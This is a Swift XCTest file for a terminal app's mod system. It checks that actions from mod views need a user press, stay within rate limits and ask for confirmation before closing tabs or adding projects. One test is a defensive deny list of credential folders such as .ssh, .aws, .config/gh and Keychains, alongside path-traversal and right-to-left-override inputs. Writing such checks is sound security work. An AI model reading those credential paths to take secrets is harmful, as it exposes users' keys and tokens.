import CoralKit
import CoralParts
import XCTest
@testable import CoralTerminal

/// A window as `ModWindowActions` sees it, on a sample workspace and a real `WorkspaceUI` (for the layout's batch). Its
/// `CoralActions` hand the window's own actions to `ran`, so nothing opens, closes or starts.
@MainActor
final class TestModWindow: ModActionWindow, CoralActionWindow {
    let modWindowID: AnyHashable
    let model: WorkspaceModel
    let actions: CoralActions
    let ui: WorkspaceUI
    var askIsUp = false
    var appearance = TerminalSettings.ThemeChoice.matchMac
    var colorTheme: LayoutLook.ThemeChoice?
    var toasts: [String] = []
    var toastActions: [() -> Void] = []
    var ran: [CoralAction] = []
    var kinds: [String: ModCopyKind] = [:]
    var groupsClosed: [String] = []
    var tabsClosed: [String] = []
    var settingsHeld = 0

    init(_ id: String, layout: CoralLayout? = nil) throws {
        modWindowID = AnyHashable(id)
        model = WorkspaceModel(source: SampleWorkspace())
        actions = CoralActions(model: model)
        let suite = "ModWindowActions-\(UUID().uuidString)"
        let defaults = try XCTUnwrap(UserDefaults(suiteName: suite))
        ui = layout.map { WorkspaceUI(defaults: defaults, layout: $0) } ?? WorkspaceUI(defaults: defaults)
        defaults.removePersistentDomain(forName: suite)
        ui.partsAvailable = { true }
        ui.toastSink = { [weak self] in self?.toasts.append($0.text) }
        actions.window = self
    }

    func showModToast(_ toast: Toast, action: (() -> Void)?) {
        toasts.append(toast.text)
        if let action { toastActions.append(action) }
    }
    func layoutProblem(_ changes: [LayoutClicks.Change]) -> String? { ui.layoutProblem(changes) }
    func changeLayout(_ changes: [LayoutClicks.Change]) -> Bool { ui.changeLayout(changes) }
    func copyKind(_ copy: String) -> ModCopyKind { kinds[copy] ?? .plain }
    func closeGroupNow(_ group: String) -> Bool {
        groupsClosed.append(group)
        return true
    }
    func closeTabNow(_ tab: String) -> Bool {
        tabsClosed.append(tab)
        return true
    }
    func holdSettingsClicks() { settingsHeld += 1 }
    /// K3+: what ran with a mod's name in its words, by the name.
    var forMod: [(CoralAction, String)] = []
    var projectsRemoved: [String] = []
    var isShownForMods = true
    func runForMod(_ action: CoralAction, mod: String, modName: String) -> ModActionRun? {
        switch action {
        case .tabPeek, .yoursOpen, .layoutSet, .projectMove:
            forMod.append((action, modName))
            return .ran
        // K3++: the window's own close, so the tests see what it puts away.
        case .overlayClose(let id):
            forMod.append((action, modName))
            return ui.closeOverlay(id, of: mod).map(ModActionRun.refused) ?? .ran
        default: return nil
        }
    }
    func removeProjectNow(_ id: String, expecting: RemoveSnapshot?, mod: String?) -> String? {
        if let expecting, RemoveSnapshot(id, in: actions.workspace) != expecting { return "the project changed while the card was up" }
        projectsRemoved.append(id)
        for tab in actions.workspace.tabs(in: id) { actions.closeTab(tab.id) }
        return actions.removeProject(id) == nil ? "its tabs didn't close" : nil
    }
    func run(_ action: CoralAction) -> Bool {
        ran.append(action)
        if case .lookAppearance(let choice) = action { appearance = choice }
        if case .lookTheme(let name) = action { colorTheme = name == "coral" ? nil : .one(name) }
        return true
    }
}

/// K3 · window actions from views (docs/39 section 3.6 and the review round): tiers, the person's activation, an
/// agent's question, a list as one layout change, the 9th of a press, the copy's window and its kind, the rate and the
/// budget given back, the names a view never runs, `tab.new` as a Terminal, renames, Settings and Appearance. Every test
/// has its own temp folder and stand-ins for the windows, the clipboard and the broker; nothing reads or writes the
/// person's own.
@MainActor
final class ModWindowActionsTests: XCTestCase {
    private var root: URL!
    private var folder: ConfigFolder!
    private var manager: PartsManager!
    private var one: TestModWindow!
    private var two: TestModWindow!
    private var copied: [String] = []
    private var clock = ContinuousClock.now

    override func setUp() async throws {
        root = FileManager.default.temporaryDirectory.appendingPathComponent("ModWindowActions-\(UUID().uuidString)").resolvingSymlinksInPath()
        folder = ConfigFolder(url: root.appendingPathComponent("App/Parts", isDirectory: true), mirrorsToDatabase: false)
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
        try folder.prepare()
        try FileManager.default.createDirectory(at: folder.url.appendingPathComponent("mods/orrery"), withIntermediateDirectories: true)
        manager = PartsManager(folder: folder, client: PartsRunnerClient())
        one = try TestModWindow("w1", layout: try CoralLayout.load(Data(PartsMenu.crewLayout.utf8)))
        two = try TestModWindow("w2")
        let windows: [any ModActionWindow] = [one, two]
        ModWindowActions.windows = { windows }
        ModWindowActions.pasteboard = { [weak self] in self?.copied.append($0) }
        ModWindowActions.stillMay = { _ in nil }
        ModWindowActions.resetRates()
        ModActionAsks.shared.reset()
        clock = .now
        ModWindowActions.now = { [weak self] in self?.clock ?? .now }
    }

    override func tearDown() async throws {
        ModWindowActions.windows = { WorkspaceWindowController.all }
        ModWindowActions.pasteboard = { _ in }
        ModWindowActions.now = { .now }
        ModActionAsks.shared.reset()
        ModWindowActions.stillMay = ModWindowActions.liveStillMay
        manager.stop()
        try? FileManager.default.removeItem(at: root)
    }

    // MARK: Helpers

    private func manifest() throws -> PartManifest {
        try PartManifest.read(Data(#"{ "id": "orrery", "name": "Orrery", "kind": "mod", "version": "1.0.0", "api": 1 }"#.utf8))
    }

    private func context(_ activation: ModActivationGrant?, window: String? = "w1", copy: String = "orrery",
                         answered: ((String, JSONValue) -> Void)? = nil) throws -> ModEffectContext {
        ModEffectContext(mod: "orrery", copy: copy, event: "go", activation: activation, project: "core-api", window: window.map(AnyHashable.init),
                         manifest: try manifest(), stale: false,
                         answer: { event, payload in
                             answered?(event, payload)
                             return answered != nil
                         })
    }

    private func press() -> ModActivationGrant { ModActivationGrant(.press) }

    private func run(_ name: String, _ args: [String: JSONValue] = [:], onResult: String? = nil) -> ModEffect {
        ModEffect(kind: "run", args: ["name": .string(name), "args": .object(args)].merging(onResult.map { ["onResult": .string($0)] } ?? [:]) { a, _ in a })
    }

    private func list(_ actions: [PartAction]) throws -> PartAction { try XCTUnwrap(PartAction.list(.array(actions.map(\.value)))) }

    private func log() -> String { PartFiles.logText(for: "orrery", in: folder) ?? "" }

    // MARK: Tiers

    /// Every name has a tier (an exhaustive switch), and the table is docs/39 section 3.2's, with the guide's lists
    /// held to it.
    func testEveryNameHasATierAndTheGuideSaysIt() {
        for name in CoralAction.Name.allCases { _ = name.fromViews; _ = name.opensOrMoves }
        let free: [CoralAction.Name] = [.tabMove, .agentsOrder, .windowMinimize, .windowZoom, .windowFullscreen, .settingsOpen, .lookAppearance, .lookTheme,
                                        .tabRename, .projectRename, .tabNew]
        for name in free { XCTAssertEqual(name.fromViews, .free, name.rawValue) }
        XCTAssertEqual(CoralAction.Name.windowClose.fromViews, .confirm)
        func names(_ list: [String]) -> [String] { list.map { String($0.split(separator: " ")[0]) } }
        for name in names(PartGuide.freeActions) { XCTAssertEqual(CoralAction.Name(rawValue: name)?.fromViews, .free, name) }
        for name in names(PartGuide.askedActions) { XCTAssertEqual(CoralAction.Name(rawValue: name)?.fromViews, .confirm, name) }
        for name in names(PartGuide.neverActions) { XCTAssertEqual(CoralAction.Name(rawValue: name)?.fromViews, .never, name) }
        for name in CoralAction.Name.allCases where name.fromViews != .never && name.byName {
            XCTAssertTrue(PartCheck.knownActions.contains(name.rawValue), name.rawValue)
        }
    }

    // MARK: The person's activation

    /// `tab.focus` from a press runs, in the copy's window; from a tick, a data change, an `onResult` or a pointer move
    /// (no activation) it is refused and logged.
    func testAPressRunsAndNothingElseDoes() throws {
        XCTAssertEqual(manager.dispatch([run("tab.focus", ["tab": .string("codex-1")])], try context(press())), [.done])
        XCTAssertEqual(one.model.selectedTabID, "codex-1")
        one.actions.perform(.tabFocus("claude-1"))
        for event in ["tick", "data", "result", "pointer"] {
            let outcome = manager.dispatch([run("tab.focus", ["tab": .string("codex-1")])],
                                           ModEffectContext(mod: "orrery", copy: "orrery", event: event, activation: nil, project: "core-api",
                                                            window: AnyHashable("w1"), manifest: try manifest(), stale: false, answer: { _, _ in false }))
            XCTAssertNotEqual(outcome, [.done], event)
        }
        XCTAssertEqual(one.model.selectedTabID, "claude-1")
        XCTAssertTrue(log().contains("and tick is none"))
        XCTAssertTrue(log().contains("tab.focus ran"))
    }

    /// `onResult` hears how it went.
    func testOnResultHearsTheOutcome() throws {
        var heard: [JSONValue] = []
        manager.dispatch([run("tab.focus", ["tab": .string("codex-1")], onResult: "done")], try context(press()) { _, payload in heard.append(payload) })
        manager.dispatch([run("tab.focus", ["tab": .string("nope")], onResult: "done")], try context(press()) { _, payload in heard.append(payload) })
        XCTAssertEqual(heard.first, .object(["ok": .bool(true)]))
        XCTAssertEqual(heard.last?["ok"], .bool(false))
    }

    /// While an agent's question is up, what changes the canvas is refused with the toast; what doesn't still runs.
    func testAnAskThatIsUpHoldsTheCanvas() throws {
        one.askIsUp = true
        XCTAssertNotEqual(manager.dispatch([run("tab.focus", ["tab": .string("codex-1")])], try context(press())), [.done])
        XCTAssertEqual(one.toasts.last, "Not changed: answer the agent's question first.")
        XCTAssertNotEqual(one.model.selectedTabID, "codex-1")
        XCTAssertEqual(manager.dispatch([run("tab.pin", ["tab": .string("codex-1")])], try context(press())), [.done])
        XCTAssertNotEqual(manager.dispatch([run("layout.toggle", ["id": .string("today")])], try context(press())), [.done])
    }

    // MARK: Lists

    /// A press with three layout actions lands as one change; one bad id in the list changes nothing anywhere, and the
    /// failed try applies nothing. A list never holds what asks (not even eight closes), nor `layout.use` with clicks.
    func testAListLandsAsOneChangeOrNotAtAll() throws {
        let before = one.ui.layout
        XCTAssertTrue(ModWindowActions.run(try list([
            PartAction("layout.toggle", args: ["id": .string("today")]), PartAction("tab.focus", args: ["tab": .string("codex-1")]),
            PartAction("layout.hide", args: ["id": .string("nope")]),
        ]), context: try context(press())))
        XCTAssertEqual(one.ui.layout, before, "nothing of the layout changed")
        XCTAssertTrue(one.ui.layoutClicks.isEmpty)
        XCTAssertNotEqual(one.model.selectedTabID, "codex-1", "nor did the action before the bad one run")
        XCTAssertTrue(one.toasts.last?.contains("no node of this layout is called \"nope\"") == true, one.toasts.last ?? "")

        XCTAssertTrue(ModWindowActions.run(try list([
            PartAction("layout.toggle", args: ["id": .string("today")]),
            PartAction("layout.select", args: ["stack": .string("board"), "child": .string("shift")]),
            PartAction("tab.focus", args: ["tab": .string("codex-1")]),
        ]), context: try context(press())))
        XCTAssertNotEqual(one.ui.layout, before)
        XCTAssertEqual(one.ui.layoutClicks.faces["board"]?.child, "shift")
        XCTAssertEqual(one.ui.layoutClicks.shown["today"]?.hidden, true)
        XCTAssertEqual(one.model.selectedTabID, "codex-1")

        // A step whose tab is gone stops the list before any of it runs.
        let at = one.model.selectedTabID
        XCTAssertTrue(ModWindowActions.run(try list([PartAction("tab.next"), PartAction("tab.pin", args: ["tab": .string("gone")])]),
                                           context: try context(press())))
        XCTAssertEqual(one.model.selectedTabID, at)
        // Eight closes of idle Terminals: none runs, and no card comes.
        let closes = Array(repeating: PartAction("tab.close", args: ["tab": .string("bench")]), count: 8)
        XCTAssertTrue(ModWindowActions.run(try list(closes), context: try context(press())))
        XCTAssertFalse(one.ran.contains(.tabClose("bench")))
        XCTAssertNil(ModActionAsks.shared.asking)
        XCTAssertTrue(log().contains("tab.close asks first, so it can't be in a list"))
        XCTAssertTrue(ModWindowActions.run(try list([PartAction("layout.use", args: ["layout": .string("coral")]),
                                                     PartAction("layout.toggle", args: ["id": .string("today")])]), context: try context(press())))
        XCTAssertTrue(log().contains("layout.use changes the layout the others name"))
    }

    /// A list that is not one (none, nine, an item that isn't an action) reaches the log with its reason.
    func testAMalformedListIsLogged() throws {
        XCTAssertNil(PartAction.list(.array(Array(repeating: PartAction("tab.next").value, count: 9))))
        let nine = try XCTUnwrap(PartAction.pressed(list: .array(Array(repeating: PartAction("tab.next").value, count: 9))))
        XCTAssertTrue(ModWindowActions.run(nine, context: try context(press())))
        XCTAssertTrue(log().contains("a list holds 1 to 8 actions, not 9"))
        let empty = try XCTUnwrap(PartAction.pressed(list: .array([])))
        XCTAssertTrue(ModWindowActions.run(empty, context: try context(press())))
        XCTAssertTrue(log().contains("not 0"))
        let odd = try XCTUnwrap(PartAction.pressed(list: .array([.number(3)])))
        XCTAssertTrue(ModWindowActions.run(odd, context: try context(press())))
        XCTAssertTrue(log().contains("item 1 of the list is not { action, args }"))
        // The renderer hands a malformed list on, so it gets here at all.
        let node = PartNode("button", props: ["label": .string("Go"), "action": .array([.number(3)])])
        guard case .action(let sent)? = node.signal("onPress") else { return XCTFail("a malformed list sent nothing") }
        XCTAssertNotNil(sent.listProblem)
    }

    /// The 9th action of one press is refused; a refused act gives its budget back.
    func testTheNinthOfAPressIsRefusedAndRefusalsGiveTheBudgetBack() throws {
        let grant = press()
        XCTAssertEqual(manager.dispatch(Array(repeating: run("tab.next"), count: 9), try context(grant)),
                       Array(repeating: .done, count: 8) + [.refused("one press does at most 8 run")])
        let other = press()
        for _ in 0..<10 { _ = manager.dispatch([run("tab.focus", ["tab": .string("gone")])], try context(other)) }
        XCTAssertEqual(manager.dispatch([run("tab.next")], try context(other)), [.done], "ten refusals spent none of it")
    }

    // MARK: Where

    /// An action runs in the copy's window, with two windows open; a copy in no window runs nothing.
    func testItRunsInTheCopysWindow() throws {
        XCTAssertEqual(manager.dispatch([run("tab.focus", ["tab": .string("codex-3")])], try context(press(), window: "w2")), [.done])
        XCTAssertEqual(two.model.selectedTabID, "codex-3")
        XCTAssertNotEqual(one.model.selectedTabID, "codex-3")
        XCTAssertEqual(manager.dispatch([run("tab.focus", ["tab": .string("codex-3")])], try context(press(), window: nil)),
                       [.refused("the view is in no window now")])
    }

    /// L11's rules hold for `run(…)` as for a press: a notices' copy runs nothing, a menu's sizes nothing and changes
    /// the layout only while its menu is open.
    func testEachCopyKindKeepsItsRules() throws {
        one.kinds = ["orrery._n_1": .notice, "orrery._m_1": .menu(open: true), "orrery._m_2": .menu(open: false)]
        XCTAssertEqual(manager.dispatch([run("tab.next")], try context(press(), copy: "orrery._n_1")),
                       [.refused("a notices' copy runs only its own act and close")])
        XCTAssertEqual(manager.dispatch([run("layout.resize", ["id": .string("today"), "px": .number(200)])], try context(press(), copy: "orrery._m_1")),
                       [.refused("a menu's copy sizes nothing")])
        XCTAssertEqual(manager.dispatch([run("layout.toggle", ["id": .string("today")])], try context(press(), copy: "orrery._m_2")),
                       [.refused("a menu's copy changes the layout only while its menu is open")])
        XCTAssertEqual(manager.dispatch([run("layout.toggle", ["id": .string("today")])], try context(press(), copy: "orrery._m_1")), [.done])
    }

    /// At most 30 window actions per mod every 10 s, spent only on what runs; past that refused, and the clock gives
    /// them back.
    func testTheRate() throws {
        for _ in 0..<5 { _ = manager.dispatch([run("tab.pin", ["tab": .string("gone")])], try context(press())) }
        for _ in 0..<30 { XCTAssertEqual(manager.dispatch([run("tab.pin", ["tab": .string("codex-1")])], try context(press())), [.done]) }
        XCTAssertEqual(manager.dispatch([run("tab.pin", ["tab": .string("codex-1")])], try context(press())),
                       [.refused("more than 30 window actions in 10 s")])
        clock += .seconds(11)
        XCTAssertEqual(manager.dispatch([run("tab.pin", ["tab": .string("codex-1")])], try context(press())), [.done])
    }

    /// The way home and the person's own clicks are never a view's, nor names Coral doesn't have, nor arguments it
    /// doesn't take.
    func testTheNamesAViewNeverRuns() throws {
        for name in ["server.stop", "layout.reset", "clipboard.write", "tab.handoff", "recipe.save"] {
            let outcome = manager.dispatch([run(name, ["server": .string("x")])], try context(press()))
            guard case .refused(let why)? = outcome.first else { return XCTFail(name) }
            XCTAssertTrue(why.contains("never runs it") || why.contains("takes"), "\(name): \(why)")
        }
        XCTAssertTrue(one.ran.isEmpty)
        XCTAssertEqual(manager.dispatch([run("tab.explode")], try context(press())), [.refused("\"tab.explode\" is not an action Coral has, nor one of this mod's commands")])
        XCTAssertEqual(manager.dispatch([run("tab.focus", ["tab": .string("codex-1"), "evil": .bool(true)])], try context(press())),
                       [.refused("tab.focus takes tab, not evil")])
        XCTAssertNotEqual(manager.dispatch([run("project.add")], try context(press())), [.done], "project.add from a view names its folder")
    }

    /// `tab.new` from a view is always a Terminal; agents.order clears with an empty list; a view renames Terminals only;
    /// Settings opens from a press, never a pointer's down, and takes no click for a moment; Appearance can be undone.
    func testWhatTheNewNamesDo() throws {
        XCTAssertEqual(manager.dispatch([run("tab.new", ["kind": .string("agent")])], try context(press())), [.done])
        XCTAssertEqual(one.ran.last, .tabNewIn(project: nil, terminal: true))
        XCTAssertEqual(manager.dispatch([run("tab.new", ["project": .string("web-app")])], try context(press())), [.done])
        XCTAssertEqual(one.ran.last, .tabNewIn(project: "web-app", terminal: true))
        XCTAssertNotEqual(manager.dispatch([run("tab.new", ["project": .string("nowhere")])], try context(press())), [.done])
        XCTAssertEqual(manager.dispatch([run("agents.order", ["tabs": .array([.string("codex-1"), .string("claude-1")])])], try context(press())), [.done])
        XCTAssertEqual(one.ran.last, .agentsOrder(["codex-1", "claude-1"]))
        XCTAssertEqual(manager.dispatch([run("agents.order", ["tabs": .array([])])], try context(press())), [.done])
        XCTAssertEqual(one.ran.last, .agentsOrder([]))
        XCTAssertNotEqual(manager.dispatch([run("agents.order", ["tabs": .array([.string(String(repeating: "a", count: 129))])])], try context(press())), [.done])

        XCTAssertEqual(manager.dispatch([run("tab.rename", ["tab": .string("bench"), "name": .string("Bench")])], try context(press())), [.done])
        XCTAssertEqual(one.model.tabs.first { $0.id == "bench" }?.title, "Bench")
        XCTAssertEqual(manager.dispatch([run("tab.rename", ["tab": .string("codex-1"), "name": .string("Claude 9")])], try context(press())),
                       [.refused("a view renames only Terminals, never an agent's tab")])
        XCTAssertNotEqual(manager.dispatch([run("tab.rename", ["tab": .string("bench"), "name": .string("a\u{202E}b")])], try context(press())), [.done])

        XCTAssertEqual(manager.dispatch([run("settings.open")], try context(ModActivationGrant(.pointerDown))),
                       [.refused("settings.open runs from a press, not a pointer's down")])
        XCTAssertEqual(manager.dispatch([run("settings.open")], try context(press())), [.done])
        XCTAssertEqual(one.settingsHeld, 1)

        XCTAssertEqual(manager.dispatch([run("look.appearance", ["appearance": .string("dark")])], try context(press())), [.done])
        XCTAssertEqual(one.toasts.last, "Mod “Orrery” set Dark")
        one.toastActions.last?()
        XCTAssertEqual(one.ran.last, .lookAppearance(.matchMac), "Undo puts it back")

        XCTAssertEqual(manager.dispatch([run("tab.move", ["tab": .string("codex-1"), "index": .number(1e8)])], try context(press())), [.done])
        // A key may pin but never move focus or open.
        XCTAssertNotEqual(manager.dispatch([run("tab.new")], try context(ModActivationGrant(.key))), [.done])
        XCTAssertEqual(manager.dispatch([run("tab.pin", ["tab": .string("codex-1")])], try context(ModActivationGrant(.key))), [.done])
    }

    /// What a view may add as a project is decided by the path's words alone, with nothing looked at on disk.
    func testWhichFoldersAViewMayAdd() {
        ModWindowActions.home = "/Users/someone"
        defer { ModWindowActions.home = NSHomeDirectory() }
        for bad in ["/", "/net/secret.example", "/net", "/Network/Servers", "/home/x", "/Volumes/USB", "/Users/someone",
                    "/Users/someone/Library/Keychains", "/Users/someone/code/../Library", "/Users/someone/./", "relative", "/a\u{202E}b",
                    // V1.6 security audit: what no mod's root may be.
                    "/Users/someone/.claude", "/Users/someone/.ssh", "/Users/someone/.config/gh", "/opt/x/.aws/y"] {
            XCTAssertNotNil(ModWindowActions.folderRefusal(bad), bad)
        }
        for good in ["/Users/someone/code/core-api", "/tmp/x", "/Users/someone/Libraryish"] { XCTAssertNil(ModWindowActions.folderRefusal(good), good) }
        XCTAssertEqual(ModWindowActions.lexical("/a//b/./c/../d"), "/a/b/d")
        XCTAssertEqual(ModWindowActions.shownFolder("/Users/someone/code/core-api"), "~/code/core-api")
        XCTAssertEqual(ModWindowActions.shownFolder("/Users/someone/code/clients/acme/very-long-folder-name/and-deeper/notes"), "~/code/…/notes")
    }
}

/// Coral's card for a view's action (docs/39 section 3.3, Figma K3.1): it arms like the consent card, every close
/// asks, Cancel keeps what it asked about and quiets the mod for 30 s, each window has its own card, VoiceOver can
/// confirm, a mod that goes takes its card with it, and `project.add` never carries a yes over.
@MainActor
final class ModActionConfirmTests: XCTestCase {
    private var root: String!
    private var window: TestModWindow!
    private var other: TestModWindow!
    private var asks: ModActionAsks { .shared }
    private var time = Date(timeIntervalSince1970: 1_000)
    private let w1 = AnyHashable("w1")

    override func setUp() async throws {
        let base = FileManager.default.temporaryDirectory.appendingPathComponent("ModActionConfirm-\(UUID().uuidString)").path
        try FileManager.default.createDirectory(atPath: base, withIntermediateDirectories: true)
        root = RealPath.of(base)!
        window = try TestModWindow("w1")
        other = try TestModWindow("w2")
        let windows: [any ModActionWindow] = [window, other]
        ModWindowActions.windows = { windows }
        ModWindowActions.resetRates()
        ModWindowActions.stillMay = { _ in nil }
        ModWindowActions.log = { _, _ in }
        asks.reset()
        asks.now = { [weak self] in self?.time ?? Date() }
        asks.isKeyWindow = { _ in true }
    }

    override func tearDown() async throws {
        asks.reset()
        asks.now = { Date() }
        ModWindowActions.stillMay = ModWindowActions.liveStillMay
        ModWindowActions.windows = { WorkspaceWindowController.all }
        ModWindowActions.broker = { .shared }
        try? FileManager.default.removeItem(atPath: root)
    }

    private func manifest(_ id: String = "codecraft", _ powers: String = "") throws -> PartManifest {
        let extra = powers.isEmpty ? "" : #", "powers": { \#(powers) }"#
        return try PartManifest.read(Data(#"{ "id": "\#(id)", "name": "World of Codecraft", "kind": "mod", "version": "1.0.0", "api": 1\#(extra) }"#.utf8))
    }

    private func context(_ manifest: PartManifest? = nil, window: String = "w1") throws -> ModEffectContext {
        let manifest = try manifest ?? self.manifest()
        return ModEffectContext(mod: manifest.id, copy: manifest.id, event: "go", activation: ModActivationGrant(.press), project: "core-api",
                                window: AnyHashable(window), manifest: manifest, stale: false, answer: { _, _ in false })
    }

    private func arm(_ in: AnyHashable = AnyHashable("w1")) {
        guard let id = asks.asking(in: `in`)?.id else { return XCTFail("no card") }
        asks.appeared(id)
        time += 0.9
    }

    private func close(_ tab: String, window: String = "w1") throws {
        XCTAssertTrue(ModWindowActions.run(PartAction("tab.close", args: ["tab": .string(tab)]), context: try context(window: window)))
    }

    /// Closing a working agent shows the card labeling the mod; Cancel keeps the tab. The verb takes no press before
    /// the card has armed, a key restarts the wait, a click whose press came before it armed counts for nothing.
    func testClosingAWorkingAgentAsksAndCancelKeepsIt() throws {
        try close("codex-1")
        let ask = try XCTUnwrap(asks.asking(in: w1))
        XCTAssertEqual(ask.title, "Mod “World of Codecraft” wants to close Latency badge in README")
        XCTAssertEqual(ask.line, "It is working.")
        XCTAssertEqual(ask.verb, "Close")
        XCTAssertNil(asks.asking(in: AnyHashable("w2")))
        asks.appeared(ask.id)
        time += 0.5
        asks.answer(confirm: true, by: .key, in: w1)
        XCTAssertNotNil(asks.asking(in: w1), "the verb waits for the card to arm")
        time += 0.5
        asks.answer(confirm: true, by: .key, in: w1)
        XCTAssertNotNil(asks.asking(in: w1), "the key restarted the wait")
        asks.mouseDown(in: w1)
        time += 0.1
        asks.typed(in: w1)
        time += 0.9
        asks.answer(confirm: true, by: .click, in: w1)
        XCTAssertNotNil(asks.asking(in: w1), "a press from before it armed")
        asks.answer(confirm: false, by: .key, in: w1)
        XCTAssertNil(asks.asking(in: w1))
        XCTAssertFalse(window.tabsClosed.contains("codex-1"))
    }

    /// Armed, the verb closes it. An idle Terminal asks too ("What runs in it stops."), and so does the window. VoiceOver's
    /// press confirms once armed, with no pointer.
    func testEveryCloseAsksAndVoiceOverCanConfirm() throws {
        try close("codex-1")
        arm()
        asks.answer(confirm: true, by: .key, in: w1)
        XCTAssertTrue(window.tabsClosed.contains("codex-1"))
        XCTAssertFalse(window.ran.contains(.tabClose("codex-1")), "closed with no ask of the window's own after the card's yes")
        try close("bench")
        let ask = try XCTUnwrap(asks.asking(in: w1))
        XCTAssertEqual(ask.title, "Mod “World of Codecraft” wants to close the Terminal bench --watch")
        XCTAssertEqual(ask.line, "What runs in it stops.")
        asks.answer(confirm: true, by: .accessibility, in: w1)
        XCTAssertNotNil(asks.asking(in: w1), "not before it arms")
        arm()
        asks.answer(confirm: true, by: .accessibility, in: w1)
        XCTAssertTrue(window.tabsClosed.contains("bench"))
        XCTAssertTrue(ModWindowActions.run(PartAction("window.close"), context: try context()))
        XCTAssertEqual(asks.asking(in: w1)?.wants, "wants to close this window")
    }

    /// A group's close asks on this card, never the window's own sheet, and closes with no sheet after the yes.
    func testAGroupsCloseAsksHere() throws {
        XCTAssertTrue(ModWindowActions.run(PartAction("group.close", args: ["group": .string("release-2")]), context: try context()))
        let ask = try XCTUnwrap(asks.asking(in: w1))
        XCTAssertEqual(ask.wants, "wants to close 2 tabs in Release 2.0")
        XCTAssertTrue(window.ran.isEmpty, "the window's own sheet never came")
        arm()
        asks.answer(confirm: true, by: .key, in: w1)
        XCTAssertEqual(window.groupsClosed, ["release-2"])
    }

    /// After Cancel the mod raises no card for 30 s; each window has its own slot; a mod that goes takes its card.
    func testCancelQuietsTheModAndEachWindowHasItsOwnCard() throws {
        try close("codex-1")
        asks.answer(confirm: false, by: .click, in: w1)
        try close("codex-1")
        XCTAssertNil(asks.asking(in: w1), "quiet after Cancel")
        time += 31
        try close("codex-1")
        XCTAssertNotNil(asks.asking(in: w1))
        // Another mod's card in the other window is not held up by this one.
        let pr = try manifest("pr-board")
        XCTAssertTrue(ModWindowActions.run(PartAction("tab.close", args: ["tab": .string("codex-3")]), context: try context(pr, window: "w2")))
        XCTAssertNotNil(asks.asking(in: AnyHashable("w2")))
        // A second card from the same mod while one is up anywhere is refused.
        XCTAssertEqual(asks.refusal(mod: "codecraft", window: AnyHashable("w9")), "this mod's card is up in another window")
        asks.forget("codecraft")
        XCTAssertNil(asks.asking(in: w1))
        XCTAssertNotNil(asks.asking(in: AnyHashable("w2")))
        // A Cancel the person didn't say (the mod went) quiets nothing.
        try close("codex-1")
        XCTAssertNotNil(asks.asking(in: w1))
        // The window closing cancels its card.
        asks.windowClosed(w1)
        XCTAssertNil(asks.asking(in: w1))
        // A mod that changed while its card was up does nothing on Close.
        ModWindowActions.stillMay = { _ in "the mod changed or went while its card was up" }
        time += 31
        try close("codex-1")
        arm()
        asks.answer(confirm: true, by: .key, in: w1)
        XCTAssertFalse(window.tabsClosed.contains("codex-1"))
    }

    /// `project.add` from a view asks, touching nothing on disk first; after Add, no mod's yes carries over there and the
    /// consent card asks. A folder that is already a project gets no mark. A folder that doesn't answer adds nothing.
    func testAProjectAModAddedNeverCarriesAYesOver() async throws {
        let store = MemoryPowerStore()
        let broker = PartBroker(store: store)
        ModWindowActions.broker = { broker }
        let mod = try manifest("codecraft", #""opens": ["links"]"#)
        let pr = try manifest("pr-board", #""opens": ["links"]"#)
        for name in ["elsewhere", "added", "plain"] { try FileManager.default.createDirectory(atPath: root + "/" + name, withIntermediateDirectories: true) }
        for m in [mod, pr] { guard case .success = broker.grant(m, project: root + "/elsewhere", programs: [:]) else { return XCTFail("no grant") } }

        XCTAssertTrue(ModWindowActions.run(PartAction("project.add", args: ["folder": .string(root + "/added")]), context: try context(mod)))
        let ask = try XCTUnwrap(asks.asking(in: w1))
        XCTAssertEqual(ask.title, "Mod “World of Codecraft” wants to add a project")
        XCTAssertEqual(ask.verb, "Add")
        XCTAssertFalse(broker.isAddedByView(root + "/added"), "nothing before Add")
        arm()
        asks.mouseDown(in: w1)
        asks.answer(confirm: true, by: .click, in: w1)
        try await until { self.window.ran.contains(.projectAddFolder(self.root + "/added")) }
        XCTAssertTrue(broker.isAddedByView(root + "/added"))
        for m in [mod, pr] {
            guard case .failure(let refusal) = broker.extend(m, to: root + "/added", programs: [:]) else { return XCTFail("a yes carried over") }
            XCTAssertTrue(refusal.reason.contains("card asks first"), refusal.reason)
        }
        // Taking a mod back everywhere keeps the mark.
        broker.revoke("pr-board")
        XCTAssertTrue(broker.isAddedByView(root + "/added"))
        let consent = ModConsent(broker: broker)
        consent.currentManifest = { _ in mod }
        consent.shown(mod, project: root + "/added")
        XCTAssertEqual(consent.gate(mod: "codecraft", project: root + "/added"), .asking)
        guard case .success = broker.extend(mod, to: root + "/plain", programs: [:]) else { return XCTFail("an unmarked project lost its carry-over") }

        // A folder that is a project already opens, with no mark.
        window.model.addProject(folder: root + "/plain", toast: false)
        let id = try XCTUnwrap(window.model.projects.first { $0.folder == root + "/plain" }?.id)
        window.actions.perform(.projectSwitch("core-api"))
        time += 31
        XCTAssertTrue(ModWindowActions.run(PartAction("project.add", args: ["folder": .string(root + "/plain")]), context: try context(mod)))
        arm()
        asks.answer(confirm: true, by: .key, in: w1)
        try await until { self.window.model.selectedProjectID == id }
        XCTAssertFalse(broker.isAddedByView(root + "/plain"))

        // A folder that isn't there adds nothing and marks nothing.
        time += 31
        XCTAssertTrue(ModWindowActions.run(PartAction("project.add", args: ["folder": .string(root + "/missing")]), context: try context(mod)))
        arm()
        asks.answer(confirm: true, by: .key, in: w1)
        try await Task.sleep(for: .milliseconds(300))
        XCTAssertFalse(window.ran.contains(.projectAddFolder(root + "/missing")))
        XCTAssertFalse(broker.isAddedByView(root + "/missing"))
    }

    /// The lookup after Add gives up after its time, off the main thread.
    func testAFolderThatDoesNotAnswerGivesUp() async {
        let started = Date()
        let found = await ModWindowActions.resolve(root + "/nothing-here", timeout: 0.2)
        XCTAssertNil(found)
        XCTAssertLessThan(Date().timeIntervalSince(started), 1)
    }

    private func until(_ condition: @escaping @MainActor () -> Bool) async throws {
        for _ in 0..<200 where !condition() { try await Task.sleep(for: .milliseconds(10)) }
        XCTAssertTrue(condition())
    }
}

/// `copy(text)` (docs/39 section 3.4): on a press only, once a press, at most 64 KB of text that shows, with Coral's
/// toast naming the mod.
@MainActor
final class CopyTests: XCTestCase {
    private var root: URL!
    private var manager: PartsManager!
    private var window: TestModWindow!
    private var copied: [String] = []

    override func setUp() async throws {
        root = FileManager.default.temporaryDirectory.appendingPathComponent("Copy-\(UUID().uuidString)").resolvingSymlinksInPath()
